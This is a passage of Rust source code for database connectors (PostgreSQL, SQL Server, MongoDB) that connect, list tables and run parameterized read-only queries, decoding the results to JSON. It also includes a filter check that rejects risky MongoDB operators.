        && let Ok(v) = row.try_get::<f64, _>(idx)
    {
        return Number::from_f64(v).map_or(Value::Null, Value::Number);
    }
    if upper == "BLOB"
        && let Ok(bytes) = row.try_get::<Vec<u8>, _>(idx)
    {
        return Value::String(BASE64_STANDARD.encode(&bytes));
    }
    if let Ok(s) = row.try_get::<String, _>(idx) {
        return Value::String(s);
    }
    if let Ok(v) = row.try_get::<i64, _>(idx) {
        return Value::Number(Number::from(v));
    }
    if let Ok(v) = row.try_get::<f64, _>(idx) {
        return Number::from_f64(v).map_or(Value::Null, Value::Number);
    }
    if let Ok(bytes) = row.try_get::<Vec<u8>, _>(idx) {
        return Value::String(BASE64_STANDARD.encode(&bytes));
    }
    Value::Null
}

// =============================================================================
// PostgreSQL Connector (sqlx)
// =============================================================================

pub(crate) fn build_postgres_options_with_host(
    req: &DbConnectParams,
    host: &str,
) -> PgConnectOptions {
    let user = if req.username.trim().is_empty() {
        "postgres"
    } else {
        req.username.trim()
    };
    let db = if req.database.trim().is_empty() {
        "postgres"
    } else {
        req.database.trim()
    };
    let ssl_mode = if req.ssl {
        PgSslMode::Require
    } else {
        PgSslMode::Disable
    };
    PgConnectOptions::new()
        .host(host)
        .port(req.port)
        .username(user)
        .password(&req.password)
        .database(db)
        .ssl_mode(ssl_mode)
}

fn pg_client_encoding(charset: &str) -> Option<&'static str> {
    match charset.trim().to_ascii_lowercase().as_str() {
        "gbk" => Some("GBK"),
        "utf8" | "utf8mb4" => Some("UTF8"),
        _ => None,
    }
}

async fn connect_postgres(
    cfg: &DataDbConfig,
    req: DbConnectParams,
) -> Result<DbConnectResult, ApiError> {
    let addrs = cfg.validate_and_resolve(&req.host, req.port).await?;
    let driver_host = pinned_driver_host(&req, &addrs);
    let opts = build_postgres_options_with_host(&req, &driver_host);

    let mut conn =
        match tokio::time::timeout(DB_CONNECT_TIMEOUT, PgConnection::connect_with(&opts)).await {
            Ok(Ok(conn)) => conn,
            Ok(Err(err)) => {
                tracing::warn!(host = %req.host, port = req.port, "PostgreSQL connection failed");
                return Ok(DbConnectResult {
                    ok: false,
                    message: format!("PostgreSQL 连接失败: {err}"),
                    ..Default::default()
                });
            }
            Err(_) => {
                return Ok(DbConnectResult {
                    ok: false,
                    message: "PostgreSQL 连接超时".to_owned(),
                    ..Default::default()
                });
            }
        };

    if let Some(enc) = pg_client_encoding(&req.charset) {
        sqlx::query("SELECT set_config('client_encoding', $1, false)")
            .bind(enc)
            .execute(&mut conn)
            .await
            .ok();
    }

    let databases: Vec<String> = match sqlx::query_scalar(
        "SELECT datname FROM pg_database WHERE datistemplate = false ORDER BY datname",
    )
    .fetch_all(&mut conn)
    .await
    {
        Ok(list) => list,
        Err(err) => {
            let _ = conn.close().await;
            return Err(ApiError::BadGateway(format!(
                "读取 PostgreSQL 数据库列表失败: {err}"
            )));
        }
    };

    let schemas: Vec<String> = match sqlx::query_scalar(
        "SELECT schema_name FROM information_schema.schemata WHERE schema_name NOT LIKE 'pg_%' AND schema_name <> 'information_schema' ORDER BY schema_name",
    )
    .fetch_all(&mut conn)
    .await
    {
        Ok(list) => list,
        Err(err) => {
            let _ = conn.close().await;
            return Err(ApiError::BadGateway(format!(
                "读取 PostgreSQL 模式列表失败: {err}"
            )));
        }
    };

    let target_schema = if req.schema.trim().is_empty() {
        "public"
    } else {
        req.schema.trim()
    };

    let mut tables = Vec::new();
    if !req.database.trim().is_empty() {
        let tbl_rows: Vec<(String, String)> = match sqlx::query_as(
            "SELECT table_name, table_type FROM information_schema.tables WHERE table_schema = $1 ORDER BY table_name",
        )
        .bind(target_schema)
        .fetch_all(&mut conn)
        .await
        {
            Ok(rows) => rows,
            Err(err) => {
                let _ = conn.close().await;
                return Err(ApiError::BadGateway(format!(
                    "读取 PostgreSQL 表列表失败: {err}"
                )));
            }
        };

        for (name, ttype) in tbl_rows {
            let kind = if ttype.eq_ignore_ascii_case("VIEW") {
                "view"
            } else {
                "table"
            };
            tables.push(DbTableInfo {
                name,
                kind: kind.to_owned(),
            });
        }
    }

    let _ = conn.close().await;
    let message = postgres_wire_display_label(&req.server_version).map_or_else(
        || "PostgreSQL 连接成功".to_owned(),
        |label| format!("{label} (PostgreSQL 协议) 连接成功"),
    );
    Ok(DbConnectResult {
        ok: true,
        databases,
        schemas,
        tables,
        message,
    })
}

async fn query_postgres(
    cfg: &DataDbConfig,
    req: DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let addrs = cfg
        .validate_and_resolve(&req.conn.host, req.conn.port)
        .await?;
    if matches!(req.mode, DbQueryMode::Sql | DbQueryMode::Flux) {
        let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::Postgres)?;
        validate_readonly_sql(&prepared.sql, SqlDialect::Postgres)?;
    }
    let driver_host = pinned_driver_host(&req.conn, &addrs);
    let opts = build_postgres_options_with_host(&req.conn, &driver_host);

    let mut conn = tokio::time::timeout(DB_CONNECT_TIMEOUT, PgConnection::connect_with(&opts))
        .await
        .map_err(|_| ApiError::GatewayTimeout("PostgreSQL 连接超时"))?
        .map_err(|err| ApiError::BadGateway(format!("PostgreSQL 连接失败: {err}")))?;

    let result = query_postgres_inner(&mut conn, &req).await;
    let _ = conn.close().await;
    result
}

async fn query_postgres_inner(
    conn: &mut PgConnection,
    req: &DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let limit = usize::try_from(req.max_rows).unwrap_or(1000);
    let mut warnings = Vec::new();
    let target_schema = if req.conn.schema.trim().is_empty() {
        "public"
    } else {
        req.conn.schema.trim()
    };

    if let Some(enc) = pg_client_encoding(&req.conn.charset) {
        sqlx::query("SELECT set_config('client_encoding', $1, false)")
            .bind(enc)
            .execute(&mut *conn)
            .await
            .ok();
    }

    match req.mode {
        DbQueryMode::Tables | DbQueryMode::Collection => {
            if req.selected_tables.is_empty() {
                return Err(ApiError::Invalid("请至少选择一个数据表或视图"));
            }
            let available: HashSet<String> = sqlx::query_scalar(
                "SELECT table_name FROM information_schema.tables WHERE table_schema = $1",
            )
            .bind(target_schema)
            .fetch_all(&mut *conn)
            .await
            .map_err(|err| ApiError::BadGateway(format!("验证 PostgreSQL 数据表失败: {err}")))?
            .into_iter()
            .collect();

            let safe_schema = escape_double_quote_ident(target_schema);
            let mut tables = Vec::with_capacity(req.selected_tables.len());
            for tbl in &req.selected_tables {
                if !available.contains(tbl) {
                    return Err(ApiError::InvalidDetail(format!(
                        "PostgreSQL 数据表或视图不存在: {tbl}"
                    )));
                }
                let safe_tbl = escape_double_quote_ident(tbl);
                let sql = format!("SELECT * FROM \"{safe_schema}\".\"{safe_tbl}\" LIMIT $1");
                let mut tx = conn.begin().await.map_err(|err| {
                    ApiError::BadGateway(format!("开启 PostgreSQL 事务失败: {err}"))
                })?;
                sqlx::query("SET TRANSACTION READ ONLY")
                    .execute(&mut *tx)
                    .await
                    .ok();
                let raw_rows = sqlx::query(&sql)
                    .bind(i64::from(req.max_rows))
                    .fetch_all(&mut *tx)
                    .await
                    .map_err(|err| {
                        ApiError::BadGateway(format!("PostgreSQL 查询表 {tbl} 失败: {err}"))
                    })?;
                tx.rollback().await.ok();

                let (mut columns, rows) = decode_pg_rows(&raw_rows);
                if columns.is_empty() {
                    let schema_cols: Vec<String> = sqlx::query_scalar(
                        "SELECT column_name FROM information_schema.columns WHERE table_schema = $1 AND table_name = $2 ORDER BY ordinal_position",
                    )
                    .bind(target_schema)
                    .bind(tbl)
                    .fetch_all(&mut *conn)
                    .await
                    .unwrap_or_default();
                    if !schema_cols.is_empty() {
                        columns = schema_cols;
                    } else if let Ok(desc) = conn.describe(&sql).await {
                        columns = desc.columns().iter().map(|c| c.name().to_owned()).collect();
                    }
                }
                tables.push(ParsedTable {
                    sheets: Some(req.selected_tables.clone()),
                    active_sheet: Some(tbl.clone()),
                    table_name: Some(tbl.clone()),
                    columns,
                    rows,
                });
            }
            Ok((tables, warnings))
        }
        DbQueryMode::Sql | DbQueryMode::Flux => {
            let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::Postgres)?;
            validate_readonly_sql(&prepared.sql, SqlDialect::Postgres)?;

            conn.execute("BEGIN READ ONLY").await.map_err(|err| {
                ApiError::BadGateway(format!("开启 PostgreSQL 只读事务失败: {err}"))
            })?;
            if !req.conn.schema.trim().is_empty() {
                sqlx::query("SELECT set_config('search_path', $1, true)")
                    .bind(target_schema)
                    .execute(&mut *conn)
                    .await
                    .ok();
            }

            let mut q = sqlx::query(&prepared.sql);
            for val in &prepared.bindings {
                q = match val {
                    SqlBindValue::Int(i) => q.bind(*i),
                    SqlBindValue::Float(f) => q.bind(*f),
                    SqlBindValue::Bool(b) => q.bind(*b),
                    SqlBindValue::Text(t) => q.bind(t.as_str()),
                };
            }

            let raw_rows_res =
                tokio::time::timeout(DB_QUERY_TIMEOUT, q.fetch_all(&mut *conn)).await;
            let described_columns: Vec<String> = if matches!(raw_rows_res, Ok(Ok(ref rows)) if rows.is_empty())
            {
                conn.describe(&prepared.sql)
                    .await
                    .map(|desc| desc.columns().iter().map(|c| c.name().to_owned()).collect())
                    .unwrap_or_default()
            } else {
                Vec::new()
            };

            conn.execute("ROLLBACK").await.ok();

            let mut raw_rows = raw_rows_res
                .map_err(|_| ApiError::GatewayTimeout("PostgreSQL 查询超时"))?
                .map_err(|err| {
                    ApiError::InvalidDetail(format!("PostgreSQL SQL 执行失败: {err}"))
                })?;
            if raw_rows.len() > limit {
                raw_rows.truncate(limit);
                warnings.push(format!("结果已截断至最大 {limit} 行"));
            }

            let (mut columns, rows) = decode_pg_rows(&raw_rows);
            if columns.is_empty() && !described_columns.is_empty() {
                columns = described_columns;
            }
            Ok((
                vec![ParsedTable {
                    sheets: Some(vec!["sql_result".to_owned()]),
                    active_sheet: Some("sql_result".to_owned()),
                    table_name: Some("sql_result".to_owned()),
                    columns,
                    rows,
                }],
                warnings,
            ))
        }
    }
}

fn decode_pg_rows(raw_rows: &[PgRow]) -> (Vec<String>, Vec<Value>) {
    let Some(first) = raw_rows.first() else {
        return (Vec::new(), Vec::new());
    };
    let columns: Vec<String> = first
        .columns()
        .iter()
        .map(|c| c.name().to_owned())
        .collect();
    let mut rows = Vec::with_capacity(raw_rows.len());
    for row in raw_rows {
        let mut obj = Map::with_capacity(columns.len());
        for (idx, col) in row.columns().iter().enumerate() {
            let val = decode_pg_cell(row, idx, col.type_info().name());
            obj.insert(col.name().to_owned(), val);
        }
        rows.push(Value::Object(obj));
    }
    (columns, rows)
}

/// Decodes PostgreSQL binary `NUMERIC` wire format (base-10000 groups) into a decimal string.
pub(crate) fn decode_pg_numeric_bytes(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 8 {
        return None;
    }
    let ndigits = u16::from_be_bytes([bytes[0], bytes[1]]) as usize;
    let weight = i16::from_be_bytes([bytes[2], bytes[3]]);
    let sign = u16::from_be_bytes([bytes[4], bytes[5]]);
    let dscale = u16::from_be_bytes([bytes[6], bytes[7]]) as usize;
    if sign != 0x0000 && sign != 0x4000 {
        // Reject NaN (0xC000), +Inf (0xD000), -Inf (0xF000), or unknown sign flags.
        return None;
    }
    if ndigits > 4_096 || dscale > 16_384 || bytes.len() < 8 + ndigits.saturating_mul(2) {
        return None;
    }
    let mut digits = Vec::with_capacity(ndigits);
    for i in 0..ndigits {
        let off = 8 + i * 2;
        let d = u16::from_be_bytes([bytes[off], bytes[off + 1]]);
        if d >= 10_000 {
            return None;
        }
        digits.push(d);
    }
    let mut out = String::new();
    if sign == 0x4000 {
        out.push('-');
    }
    if ndigits == 0 {
        out.push('0');
        if dscale > 0 {
            out.push('.');
            for _ in 0..dscale {
                out.push('0');
            }
        }
        return Some(out);
    }
    let int_groups = if weight < 0 {
        0usize
    } else {
        (weight as usize) + 1
    };
    if int_groups == 0 {
        out.push('0');
    } else {
        for g in 0..int_groups {
            let d = digits.get(g).copied().unwrap_or(0);
            if g == 0 {
                out.push_str(&d.to_string());
            } else {
                use std::fmt::Write;
                let _ = write!(out, "{d:04}");
            }
        }
    }
    if dscale > 0 {
        out.push('.');
        let mut frac = String::new();
        let leading_zero_groups = if weight < -1 {
            usize::try_from(-(i32::from(weight) + 1)).unwrap_or(0)
        } else {
            0
        };
        for _ in 0..leading_zero_groups {
            if frac.len() >= dscale {
                break;
            }
            frac.push_str("0000");
        }
        let start_idx = int_groups;
        let mut idx = start_idx;
        while frac.len() < dscale {
            let d = digits.get(idx).copied().unwrap_or(0);
            use std::fmt::Write;
            let _ = write!(frac, "{d:04}");
            idx += 1;
        }
        frac.truncate(dscale);
        out.push_str(&frac);
    }
    Some(out)
}

fn decode_pg_cell(row: &PgRow, idx: usize, type_name: &str) -> Value {
    if let Ok(raw) = row.try_get_raw(idx)
        && raw.is_null()
    {
        return Value::Null;
    }
    let upper = type_name.to_ascii_uppercase();
    if matches!(upper.as_str(), "NUMERIC" | "DECIMAL")
        && let Ok(raw) = row.try_get_raw(idx)
        && !raw.is_null()
    {
        match raw.format() {
            sqlx::postgres::PgValueFormat::Binary => {
                if let Ok(bytes) = raw.as_bytes() {
                    if let Some(text) = decode_pg_numeric_bytes(bytes) {
                        return parse_decimal_cell_text(&text);
                    }
                    return Value::Null;
                }
            }
            sqlx::postgres::PgValueFormat::Text => {
                if let Ok(text) = raw.as_str() {
                    return parse_decimal_cell_text(text);
                }
            }
        }
    }
    if upper == "BOOL"
        && let Ok(v) = row.try_get::<bool, _>(idx)
    {
        return Value::Bool(v);
    }
    if matches!(upper.as_str(), "INT2" | "INT4" | "INT8") {
        if let Ok(v) = row.try_get::<i64, _>(idx) {
            return Value::Number(Number::from(v));
        }
        if let Ok(v) = row.try_get::<i32, _>(idx) {
            return Value::Number(Number::from(v));
        }
        if let Ok(v) = row.try_get::<i16, _>(idx) {
            return Value::Number(Number::from(v));
        }
    }
    if matches!(upper.as_str(), "FLOAT4" | "FLOAT8") {
        if let Ok(v) = row.try_get::<f64, _>(idx) {
            return Number::from_f64(v).map_or(Value::Null, Value::Number);
        }
        if let Ok(v) = row.try_get::<f32, _>(idx) {
            return Number::from_f64(f64::from(v)).map_or(Value::Null, Value::Number);
        }
    }
    if (upper == "JSON" || upper == "JSONB")
        && let Ok(v) = row.try_get::<Value, _>(idx)
    {
        return v;
    }
    if upper == "UUID" {
        if let Ok(raw) = row.try_get_raw(idx)
            && let Ok(bytes) = raw.as_bytes()
            && let Ok(uuid) = Uuid::from_slice(bytes)
        {
            return Value::String(uuid.to_string());
        }
        if let Ok(s) = row.try_get::<String, _>(idx) {
            return Value::String(s);
        }
    }
    if upper == "DATE"
        && let Ok(v) = row.try_get::<chrono::NaiveDate, _>(idx)
    {
        return Value::String(v.to_string());
    }
    if upper == "TIMESTAMP"
        && let Ok(v) = row.try_get::<chrono::NaiveDateTime, _>(idx)
    {
        return Value::String(v.format("%Y-%m-%d %H:%M:%S").to_string());
    }
    if upper == "TIMESTAMPTZ"
        && let Ok(v) = row.try_get::<chrono::DateTime<chrono::Utc>, _>(idx)
    {
        return Value::String(v.to_rfc3339());
    }
    if let Ok(s) = row.try_get::<String, _>(idx) {
        return Value::String(s);
    }
    if let Ok(bytes) = row.try_get::<Vec<u8>, _>(idx) {
        return Value::String(BASE64_STANDARD.encode(&bytes));
    }
    Value::Null
}

// =============================================================================
// SQL Server Connector (tiberius)
// =============================================================================

pub(crate) fn build_tds_config(req: &DbConnectParams) -> TdsConfig {
    let mut config = TdsConfig::new();
    config.host(req.host.trim());
    config.port(req.port);
    let user = if req.username.trim().is_empty() {
        "sa"
    } else {
        req.username.trim()
    };
    config.authentication(AuthMethod::sql_server(user, req.password.as_str()));
    if !req.database.trim().is_empty() {
        config.database(req.database.trim());
    }
    if req.ssl {
        config.encryption(EncryptionLevel::Required);
    } else {
        config.encryption(EncryptionLevel::NotSupported);
    }
    if req.trust_server_certificate {
        config.trust_cert();
    }
    config
}

async fn connect_tds_client(
    cfg: &DataDbConfig,
    req: &DbConnectParams,
) -> Result<TdsClient<tokio_util::compat::Compat<TcpStream>>, ApiError> {
    let addrs = cfg.validate_and_resolve(&req.host, req.port).await?;
    connect_tds_client_with_addrs(req, &addrs).await
}

async fn connect_tds_client_with_addrs(
    req: &DbConnectParams,
    addrs: &[SocketAddr],
) -> Result<TdsClient<tokio_util::compat::Compat<TcpStream>>, ApiError> {
    let tds_cfg = build_tds_config(req);

    let tcp = tokio::time::timeout(DB_CONNECT_TIMEOUT, connect_pinned_tcp(addrs))
        .await
        .map_err(|_| ApiError::GatewayTimeout("SQL Server TCP 连接超时"))??;
    tcp.set_nodelay(true).ok();

    tokio::time::timeout(
        DB_CONNECT_TIMEOUT,
        TdsClient::connect(tds_cfg, tcp.compat_write()),
    )
    .await
    .map_err(|_| ApiError::GatewayTimeout("SQL Server 握手超时"))?
    .map_err(|err| ApiError::BadGateway(format!("SQL Server 连接失败: {err}")))
}

async fn connect_mssql(
    cfg: &DataDbConfig,
    req: DbConnectParams,
) -> Result<DbConnectResult, ApiError> {
    let mut client = match connect_tds_client(cfg, &req).await {
        Ok(c) => c,
        Err(ApiError::Forbidden(msg)) => return Err(ApiError::Forbidden(msg)),
        Err(ApiError::Invalid(msg)) => return Err(ApiError::Invalid(msg)),
        Err(err) => {
            tracing::warn!(host = %req.host, port = req.port, "SQL Server connection failed");
            return Ok(DbConnectResult {
                ok: false,
                message: err.to_string(),
                ..Default::default()
            });
        }
    };

    let dbs_stream = client
        .simple_query("SELECT name FROM sys.databases WHERE state = 0 ORDER BY name")
        .await
        .map_err(|err| ApiError::BadGateway(format!("获取 SQL Server 数据库列表失败: {err}")))?;
    let dbs_rows = dbs_stream
        .into_first_result()
        .await
        .map_err(|err| ApiError::BadGateway(format!("读取 SQL Server 数据库列表失败: {err}")))?;
    let databases: Vec<String> = dbs_rows
        .iter()
        .filter_map(|r| r.get::<&str, _>(0).map(str::to_owned))
        .collect();

    let mut tables = Vec::new();
    if !req.database.trim().is_empty() {
        let tbl_stream = client
            .simple_query(
                "SELECT TABLE_SCHEMA, TABLE_NAME, TABLE_TYPE FROM INFORMATION_SCHEMA.TABLES ORDER BY TABLE_SCHEMA, TABLE_NAME",
            )
            .await
            .map_err(|err| ApiError::BadGateway(format!("获取 SQL Server 数据表失败: {err}")))?;
        let tbl_rows = tbl_stream
            .into_first_result()
            .await
            .map_err(|err| ApiError::BadGateway(format!("读取 SQL Server 数据表失败: {err}")))?;
        for row in tbl_rows {
            let schema = row.get::<&str, _>(0).unwrap_or("dbo");
            let name = row.get::<&str, _>(1).unwrap_or("");
            let ttype = row.get::<&str, _>(2).unwrap_or("BASE TABLE");
            let full_name = if schema == "dbo" {
                name.to_owned()
            } else {
                format!("{schema}.{name}")
            };
            let kind = if ttype.eq_ignore_ascii_case("VIEW") {
                "view"
            } else {
                "table"
            };
            tables.push(DbTableInfo {
                name: full_name,
                kind: kind.to_owned(),
            });
        }
    }

    Ok(DbConnectResult {
        ok: true,
        databases,
        schemas: Vec::new(),
        tables,
        message: "SQL Server 连接成功".to_owned(),
    })
}

async fn query_mssql(
    cfg: &DataDbConfig,
    req: DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let addrs = cfg
        .validate_and_resolve(&req.conn.host, req.conn.port)
        .await?;
    if matches!(req.mode, DbQueryMode::Sql | DbQueryMode::Flux) {
        let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::Mssql)?;
        validate_readonly_sql(&prepared.sql, SqlDialect::Mssql)?;
    }
    let mut client = connect_tds_client_with_addrs(&req.conn, &addrs).await?;
    let mut warnings = Vec::new();
    if req.conn.server_version.contains("2000") {
        warnings.push("SQL Server 2000 使用兼容 TOP 查询模式".to_owned());
    }
    let limit = usize::try_from(req.max_rows).unwrap_or(1000);

    match req.mode {
        DbQueryMode::Tables | DbQueryMode::Collection => {
            if req.selected_tables.is_empty() {
                return Err(ApiError::Invalid("请至少选择一个数据表或视图"));
            }
            let tbl_stream = client
                .simple_query("SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES")
                .await
                .map_err(|err| {
                    ApiError::BadGateway(format!("验证 SQL Server 数据表失败: {err}"))
                })?;
            let tbl_rows = tbl_stream.into_first_result().await.map_err(|err| {
                ApiError::BadGateway(format!("读取 SQL Server 表清单失败: {err}"))
            })?;

            let mut available = HashMap::new();
            for row in tbl_rows {
                let schema = row.get::<&str, _>(0).unwrap_or("dbo").to_owned();
                let name = row.get::<&str, _>(1).unwrap_or("").to_owned();
                if schema == "dbo" {
                    available.insert(name.clone(), (schema.clone(), name.clone()));
                }
                available.insert(format!("{schema}.{name}"), (schema, name));
            }

            let mut tables = Vec::with_capacity(req.selected_tables.len());
            for selected in &req.selected_tables {
                let Some((schema, name)) = available.get(selected) else {
                    return Err(ApiError::InvalidDetail(format!(
                        "SQL Server 数据表或视图不存在: {selected}"
                    )));
                };
                let sql = format!(
                    "SELECT TOP ({}) * FROM [{}].[{}]",
                    req.max_rows,
                    escape_bracket_ident(schema),
                    escape_bracket_ident(name)
                );
                let mut stream = client.simple_query(sql).await.map_err(|err| {
                    ApiError::BadGateway(format!("SQL Server 查询表 {selected} 失败: {err}"))
                })?;
                let stream_cols: Vec<String> = stream
                    .columns()
                    .await
                    .ok()
                    .flatten()
                    .map(|cols| cols.iter().map(|c| c.name().to_owned()).collect())
                    .unwrap_or_default();
                let rows_raw = stream.into_first_result().await.map_err(|err| {
                    ApiError::BadGateway(format!("读取 SQL Server 结果失败: {err}"))
                })?;
                let (mut columns, rows) = decode_tds_rows(&rows_raw);
                if columns.is_empty() && !stream_cols.is_empty() {
                    columns = stream_cols;
                }
                if columns.is_empty() {
                    let mut meta_q = tiberius::Query::new(
                        "SELECT COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_SCHEMA = @P1 AND TABLE_NAME = @P2 ORDER BY ORDINAL_POSITION",
                    );
                    meta_q.bind(schema.as_str());
                    meta_q.bind(name.as_str());
                    if let Ok(meta_stream) = meta_q.query(&mut client).await
                        && let Ok(meta_rows) = meta_stream.into_first_result().await
                    {
                        columns = meta_rows
                            .iter()
                            .filter_map(|r| r.get::<&str, _>(0).map(str::to_owned))
                            .collect();
                    }
                }
                tables.push(ParsedTable {
                    sheets: Some(req.selected_tables.clone()),
                    active_sheet: Some(selected.clone()),
                    table_name: Some(selected.clone()),
                    columns,
                    rows,
                });
            }
            Ok((tables, warnings))
        }
        DbQueryMode::Sql | DbQueryMode::Flux => {
            let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::Mssql)?;
            validate_readonly_sql(&prepared.sql, SqlDialect::Mssql)?;

            let mut query = tiberius::Query::new(prepared.sql);
            for val in &prepared.bindings {
                match val {
                    SqlBindValue::Int(i) => query.bind(*i),
                    SqlBindValue::Float(f) => query.bind(*f),
                    SqlBindValue::Bool(b) => query.bind(*b),
                    SqlBindValue::Text(t) => query.bind(t.as_str()),
                }
            }
            let mut stream = tokio::time::timeout(DB_QUERY_TIMEOUT, query.query(&mut client))
                .await
                .map_err(|_| ApiError::GatewayTimeout("SQL Server 查询超时"))?
                .map_err(|err| {
                    ApiError::InvalidDetail(format!("SQL Server SQL 执行失败: {err}"))
                })?;
            let stream_cols: Vec<String> = stream
                .columns()
                .await
                .ok()
                .flatten()
                .map(|cols| cols.iter().map(|c| c.name().to_owned()).collect())
                .unwrap_or_default();
            let mut rows_raw = stream.into_first_result().await.map_err(|err| {
                ApiError::InvalidDetail(format!("读取 SQL Server 结果失败: {err}"))
            })?;
            if rows_raw.len() > limit {
                rows_raw.truncate(limit);
                warnings.push(format!("结果已截断至最大 {limit} 行"));
            }
            let (mut columns, rows) = decode_tds_rows(&rows_raw);
            if columns.is_empty() && !stream_cols.is_empty() {
                columns = stream_cols;
            }
            Ok((
                vec![ParsedTable {
                    sheets: Some(vec!["sql_result".to_owned()]),
                    active_sheet: Some("sql_result".to_owned()),
                    table_name: Some("sql_result".to_owned()),
                    columns,
                    rows,
                }],
                warnings,
            ))
        }
    }
}

fn decode_tds_rows(raw_rows: &[tiberius::Row]) -> (Vec<String>, Vec<Value>) {
    let Some(first) = raw_rows.first() else {
        return (Vec::new(), Vec::new());
    };
    let columns: Vec<String> = first
        .columns()
        .iter()
        .map(|c| c.name().to_owned())
        .collect();
    let mut rows = Vec::with_capacity(raw_rows.len());
    for row in raw_rows {
        let mut obj = Map::with_capacity(columns.len());
        for (idx, col) in row.columns().iter().enumerate() {
            let col_data = row.try_get::<ColumnData<'_>, _>(idx).ok().flatten();
            let val = col_data.map_or(Value::Null, |d| decode_tds_column_data(&d));
            obj.insert(col.name().to_owned(), val);
        }
        rows.push(Value::Object(obj));
    }
    (columns, rows)
}

fn decode_tds_column_data(data: &ColumnData<'_>) -> Value {
    match data {
        ColumnData::U8(Some(v)) => Value::Number(Number::from(*v)),
        ColumnData::I16(Some(v)) => Value::Number(Number::from(*v)),
        ColumnData::I32(Some(v)) => Value::Number(Number::from(*v)),
        ColumnData::I64(Some(v)) => Value::Number(Number::from(*v)),
        ColumnData::F32(Some(v)) => {
            Number::from_f64(f64::from(*v)).map_or(Value::Null, Value::Number)
        }
        ColumnData::F64(Some(v)) => Number::from_f64(*v).map_or(Value::Null, Value::Number),
        ColumnData::Bit(Some(v)) => Value::Bool(*v),
        ColumnData::String(Some(v)) => Value::String(v.to_string()),
        ColumnData::Guid(Some(v)) => Value::String(v.to_string()),
        ColumnData::Numeric(Some(v)) => {
            let s = v.to_string();
            s.parse::<f64>()
                .ok()
                .filter(|f| f.is_finite())
                .and_then(Number::from_f64)
                .map_or_else(|| Value::String(s), Value::Number)
        }
        ColumnData::DateTime(Some(dt)) => Value::String(format!("{dt:?}")),
        ColumnData::SmallDateTime(Some(dt)) => Value::String(format!("{dt:?}")),
        ColumnData::DateTime2(Some(dt)) => Value::String(format!("{dt:?}")),
        ColumnData::DateTimeOffset(Some(dt)) => Value::String(format!("{dt:?}")),
        ColumnData::Date(Some(d)) => Value::String(format!("{d:?}")),
        ColumnData::Time(Some(t)) => Value::String(format!("{t:?}")),
        ColumnData::Xml(Some(x)) => Value::String(x.to_string()),
        ColumnData::Binary(Some(b)) => Value::String(BASE64_STANDARD.encode(b.as_ref())),
        _ => Value::Null,
    }
}

// =============================================================================
// MongoDB Connector (mongodb 3.10)
// =============================================================================

pub(crate) fn build_mongo_options_with_host(
    req: &DbConnectParams,
    host: &str,
) -> MongoClientOptions {
    let mut opts = MongoClientOptions::default();
    opts.hosts = vec![ServerAddress::Tcp {
        host: host.to_owned(),
        port: Some(req.port),
    }];
    opts.connect_timeout = Some(DB_CONNECT_TIMEOUT);
    opts.server_selection_timeout = Some(DB_CONNECT_TIMEOUT);
    if req.ssl {
        let tls_opts = if req.trust_server_certificate {
            MongoTlsOptions::builder()
                .allow_invalid_certificates(true)
                .build()
        } else {
            MongoTlsOptions::builder().build()
        };
        opts.tls = Some(MongoTls::Enabled(tls_opts));
    }
    if !req.username.trim().is_empty() {
        let auth_source = {
            let s = req.schema.trim();
            if s.is_empty() { "admin" } else { s }
        };
        opts.credential = Some(
            MongoCredential::builder()
                .username(req.username.trim().to_owned())
                .password(req.password.clone())
                .source(auth_source.to_owned())
                .build(),
        );
    }
    opts
}

fn validate_safe_mongo_filter_value(val: &Value) -> Result<(), ApiError> {
    match val {
        Value::Object(map) => {
            for (key, child) in map {
                let lower = key.trim().to_ascii_lowercase();
                if matches!(
                    lower.as_str(),
                    "$where" | "$function" | "$accumulator" | "$out" | "$merge"
                ) {
                    return Err(ApiError::InvalidDetail(format!(
                        "安全策略拒绝执行受限 MongoDB 运算符: {key}"
                    )));
                }
                validate_safe_mongo_filter_value(child)?;
            }
            Ok(())
        }
        Value::Array(items) => {
            for item in items {
                validate_safe_mongo_filter_value(item)?;
            }
            Ok(())
        }
        _ => Ok(()),
    }
}

fn interpolate_mongo_string_literal(raw: &str, params: &HashMap<String, String>) -> String {
    let bytes = raw.as_bytes();
    let mut out = String::with_capacity(raw.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'{'
            && bytes.get(i + 1) == Some(&b'{')
            && let Some(rel_end) = raw[i + 2..].find("}}")
        {
            let key = raw[i + 2..i + 2 + rel_end].trim();
            if !key.is_empty()
                && key
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-'))
            {
                if let Some(val) = params.get(key) {
                    out.push_str(val);
                }
                i += 2 + rel_end + 2;
                continue;
            }
        }
        if bytes[i] == b'{'
            && let Some(rel_end) = raw[i + 1..].find('}')
        {
            let inner = &raw[i + 1..i + 1 + rel_end];
            if !inner.contains('{') && !inner.contains('\n') && !inner.contains('\r') {
                if let Some(key) = inner.strip_prefix(':')
                    && !key.is_empty()
                    && (key.as_bytes()[0].is_ascii_alphabetic() || key.as_bytes()[0] == b'_')
                    && key
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
                {
                    if let Some(val) = params.get(key) {
                        out.push_str(val);
                    }
                    i += 1 + rel_end + 1;
                    continue;
                } else if let Some((key, default_val)) = inner.split_once(':')
                    && !key.is_empty()
                    && (key.as_bytes()[0].is_ascii_alphabetic() || key.as_bytes()[0] == b'_')
                    && key
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
                {
                    let resolved = params
                        .get(key)
                        .filter(|v| !v.is_empty())
                        .map(String::as_str)
                        .unwrap_or(default_val);
                    out.push_str(resolved);
                    i += 1 + rel_end + 1;
                    continue;
                }
            }
        }
        if let Some(ch) = raw[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            i += 1;
        }
    }
    out
}

